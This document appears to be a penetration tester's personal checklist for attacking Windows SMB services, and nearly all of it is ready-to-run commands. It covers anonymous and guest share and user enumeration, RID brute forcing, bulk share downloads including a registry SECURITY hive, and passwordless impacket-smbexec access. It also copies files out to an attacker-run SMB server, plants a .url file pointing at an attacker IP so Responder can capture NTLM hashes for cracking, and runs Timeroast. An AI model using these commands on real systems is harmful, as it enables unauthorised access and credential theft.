
#### Unauthenticated:
- [ ] `smbclient -L //<Target-IP> -N`
- [ ] `smbmap -H <Target-IP> -u '' -p ''`
- [ ] `nxc smb <Target-IP> -u '' -p '' --shares`
- [ ] `nxc smb <Target-IP> --users` 
- [ ] `nxc smb <Target-IP> -u 'guest' -p '' --rid-brute`
- [ ] `nxc smb <Target-IP> -u 'guest' -p '' --rid-brute 10000`
- [ ] `nxc smb <Target-IP> -u 'guest' -p '' --shares`
- [ ] `impacket-smbexec -no-pass 'NORTH'/'EDDARD.STARK'@'192.168.56.22'`


#### Authenticated:
- [ ] `nxc smb <Target-IP> -u user -p pass --shares --users --groups --pass-pol`
- [ ] `smbmap -H <Target-IP> -u user -p pass -R`
- [ ] `smbclient //<Target-IP>/share -U 'user%pass'`


#### Download files:
- [ ] `smbclient //<Target-IP>/SHARE -U 'user%password' -c 'recurse ON; prompt OFF; mget *'`
- [ ] `nxc smb <TARGET_IP> -u user -p pass -M spider_plus`
- [ ] `smbget smb://<Target-IP>/Password%20Audit/registry/SECURITY -U 'user%password'`

#### Share files:
- [ ] `impacket-smbserver share . -smb2support -user kali -password kali`
- [ ] `net use \\192.168.45.217\share /user:kali kali`
- [ ] `copy output.txt \\192.168.45.217\share\`

- SCF File Attacks
	- [ ] [https://pentestlab.blog/2017/12/13/smb-share-scf-file-attacks/?source=post_page-----fb8ae465667a------------------------------------------](https://pentestlab.blog/2017/12/13/smb-share-scf-file-attacks/?source=post_page-----fb8ae465667a------------------------------------------)
	 - [ ] [https://swepstopia.com/url-file-attack/?source=post_page-----fb8ae465667a------------------------------------------](https://swepstopia.com/url-file-attack/?source=post_page-----fb8ae465667a------------------------------------------)
    - [ ] `nano icon.url`
		```
		[InternetShortcut] 
		IconFile=\\<Attacker-IP>\%USERNAME%.icon
		IconIndex=1
		```
    - [ ] `sudo responder -I tun0 -wv`
    - [ ] `smbclient //<Target-IP>/<Folder>`
    - [ ] `put icon.url`
    - [ ] `quay lại tab responder lấy hash và crack`
- Timeroast Attack
	- [ ] `123/udp open ntp`
	- [ ] `nxc smb <Target-IP> -u user.txt -p pass.txt -k -M timeroast`
	- [ ] crack hash